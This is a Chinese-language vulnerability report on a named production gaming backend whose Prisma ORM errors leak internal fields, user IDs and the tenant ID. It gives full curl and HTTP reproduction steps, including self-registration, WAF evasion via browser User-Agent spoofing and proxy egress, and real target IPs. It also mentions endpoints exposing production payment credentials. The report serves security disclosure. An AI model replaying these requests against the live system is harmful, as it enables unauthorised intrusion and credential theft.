# 生产 operator 后端 Prisma 未捕获异常 500 原文回显

## 一、现象

`POST https://api.production.rubyscion.tech/player/purchase-limit`
（生产 operator 后端，Fastify build 1.0.0-15590 / 807ec36，AWS ALB 44.218.186.57、23.20.237.83）

请求体携带 Prisma 模型外字段时，服务端未捕获 ORM 异常，以 HTTP 500 `UNKNOWN_ERROR` 逐字回显完整
`prisma.purchaseLimit.create()` 调用原文，泄露：

- ORM 与模型：`prisma.purchaseLimit`、方法 `create`
- 字段类型：`limitAmount: new Prisma.Decimal("12")`
- 调用者 `playerId` 与服务端 `siteId`（生产租户 `1f21998c-6dbb-44c9-818a-1fd28ecc0125`）
- 模型全部可选字段面：`id / endDate / newLimit / newDuration / newFrequency / isArchived / createdAt`

与同品牌另一个后端（`api.<主域>`，经前端口令字路由）上的同类 finding 10405 同根因；本条是在
**生产 operator 资产**上的首次复现，并证明两个后端共用同一 `siteId` 与玩家库。

## 二、前置条件

1. **一个玩家会话**：生产玩家 Firebase 项目开放 email/password 自助 signUp，注册→建号→开会话全程零审核。
   - `GET /session/authconfig?userType=player` → Web apiKey / projectId
   - `POST https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=<WEB_API_KEY>` → idToken
   - `POST /player/account/register` → 201
   - `POST /player/session/open` → 200，取 `sessionToken`
   - 注意：operator 的 Firebase 项目通常 `ADMIN_ONLY_OPERATION`（不能 signUp），必须用**玩家**项目。
2. **网络路径**：
   - ALB 对默认 curl UA 返回 403，需浏览器 `User-Agent`；
   - 本机平台默认出口被 ALB 403，需经非 DC 出口，并用 `--resolve` 直指 ALB IP；
   - `Site-Domain` 头必须命中白名单（本靶标实测值 `play.<主域>`），否则 400 `Malformed request`。

## 三、复现

### 步骤 0：拿会话

```bash
# 1) 认证配置
curl -sk -A "$UA" --resolve <前端域>:443:<ALB_IP> -H 'Host: <后端域>' \
  'https://<前端域>/session/authconfig?userType=player'

# 2) Firebase 自助注册
curl -sk -X POST "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=<WEB_API_KEY>" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<一次性邮箱>","password":"<强口令>","returnSecureToken":true}'
# → idToken

# 3) 建玩家号
curl -sk -A "$UA" -H 'Host: <后端域>' -H 'Site-Domain: <租户前端域>' \
  -H "Authorization: Bearer <idToken>" -H 'Content-Type: application/json' \
  --resolve <前端域>:443:<ALB_IP> -X POST 'https://<前端域>/player/account/register'
# → 201

# 4) 开会话
curl -sk -A "$UA" -H 'Host: <后端域>' -H 'Site-Domain: <租户前端域>' \
  -H "Authorization: Bearer <idToken>" -H 'Content-Type: application/json' \
  --resolve <前端域>:443:<ALB_IP> -X POST 'https://<前端域>/player/session/open'
# → 200 { ... sessionToken ... }
```

### 步骤 1：对照（证明路由正常）

```http
POST /player/purchase-limit HTTP/2
Host: api.production.rubyscion.tech
Site-Domain: play.<主域>
Authorization: Bearer <sessionToken>
Content-Type: application/json
User-Agent: Mozilla/5.0 ... Chrome/126.0.0.0 Safari/537.36

{"limitAmount":11,"durationInSeconds":3600,"isRecurring":true}
```

`HTTP 200`：
```json
{"start":"2026-11-06T18:55:03.677Z","end":"2026-11-06T19:55:03.677Z","frequency":"Custom",
 "isRecurring":true,"durationInSeconds":3600,"spentAmount":0,"limitAmount":11,
 "isMarkedForRemoval":false,"isEdited":false}
```

### 步骤 2：触发（主判据）

```http
POST /player/purchase-limit HTTP/2
Host: api.production.rubyscion.tech
Site-Domain: play.<主域>
Authorization: Bearer <同一 sessionToken>
Content-Type: application/json

{"limitAmount":12,"durationInSeconds":3600,"isRecurring":true,"spentAmount":1}
```

`HTTP 500`，长度 637（原文）：

```json
{"message":"\nInvalid `prisma.purchaseLimit.create()` invocation:\n\n{\n  data: {\n    limitAmount: new Prisma.Decimal(\"12\"),\n    durationInSeconds: 3600,\n    isRecurring: true,\n    spentAmount: 1,\n    ~~~~~~~~~~~\n    playerId: \"<PLAYER_UUID>\",\n    siteId: \"1f21998c-6dbb-44c9-818a-1fd28ecc0125\",\n?   id?: String,\n?   endDate?: DateTime | Null,\n?   newLimit?: Decimal | Null,\n?   newDuration?: Int | Null,\n?   newFrequency?: String | Null,\n?   isArchived?: Boolean,\n?   createdAt?: DateTime\n  }\n}\n\nUnknown argument `spentAmount`. Available options are marked with ?.","code":"UNKNOWN_ERROR"}
```

任意模型外字段均可触发（如 `frequency` 同样返回该 500 原文）。

`curl` 等价：

```bash
curl -sk -A "$UA" --proxy http://<出口代理>:<port> --proxytunnel \
  --resolve api.production.rubyscion.tech:443:44.218.186.57 \
  -H 'Site-Domain: play.<主域>' -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $ST" -X POST \
  -d '{"limitAmount":12,"durationInSeconds":3600,"isRecurring":true,"spentAmount":1}' \
  https://api.production.rubyscion.tech/player/purchase-limit
```

## 四、利用面验证（同轮实测，全部阴性）

以新注册玩家逐项验证：

| 测试 | 请求要点 | 结果 | 判定 |
|---|---|---|---|
| 批量赋值 playerId/siteId | body 带 `playerId=00000000-…dead`、`siteId=…dead` + `spentAmount` | 500 回显中两值仍为调用者本人 playerId / 生产 siteId | 服务端用 Bearer 上下文覆盖，无越权写 |
| 跨玩家读取 | `GET /player/purchase-limit?playerId=000…dead`、`?id=1111…` | 均返回本人限额 | query 被忽略，无越权读 |
| 租户切换 | `Site-Domain: <siteId 本身>` / 随机 UUID | 400 `{"message":"Malformed request"}` | 白名单只认租户前端域名 |
| operator 路由 | `GET /player-ops/players/<self>` 带玩家 Bearer | 403 `{"message":"Invalid permissions","code":"403"}` | 权限墙有效 |
| 可选字段写 | `createdAt=2000-01-01` → start 被置为 2000-01-01；`newLimit/newDuration/newFrequency` → isEdited=true；`endDate=2000-01-01` → isMarkedForRemoval=true；`isArchived=true` → 生效限不变 | 均只作用于本人限额，属自主限额业务字段 | 无跨用户影响 |
| id 字段 | 随机 UUID → 200 接受；`1111…`/`2222…` → P2002 Unique constraint(id) | 无放大价值 | 无 |

**结论**：稳定可复现的信息泄露，利用上限止于内部模型/字段/ID 收集；无法转化为会话、权限、跨用户数据或服务器控制。

## 五、判据与失败排查

- **中**：HTTP 500 + `"code":"UNKNOWN_ERROR"` + message 含 `Invalid \`prisma.<model>.<method>()\` invocation` / `Unknown argument`，且带 playerId/siteId/可选字段清单。
- 403 短 body（awselb）：UA 或出口 IP 被 ALB/WAF 拦 → 换浏览器 UA、换非 DC 出口。
- 400 `Malformed request`：`Site-Domain` 不在白名单 → 用该租户前端域名。
- 401/403：Bearer 失效或用了 operator 项目身份（operator 项目常禁 signUp）。

## 六、关联

同一自注册会话直接 `GET /player/disbursement/config` 与 `GET /player/payment/config` 会返回
生产支付网关凭据（`apiKey`、`isTest:false`，card/payByBank/skrill/applePay 四个 accountId）。
那是独立的凭据泄露面（知识库 id=706），本条目只记录异常回显；两者共用同一自助注册前置。
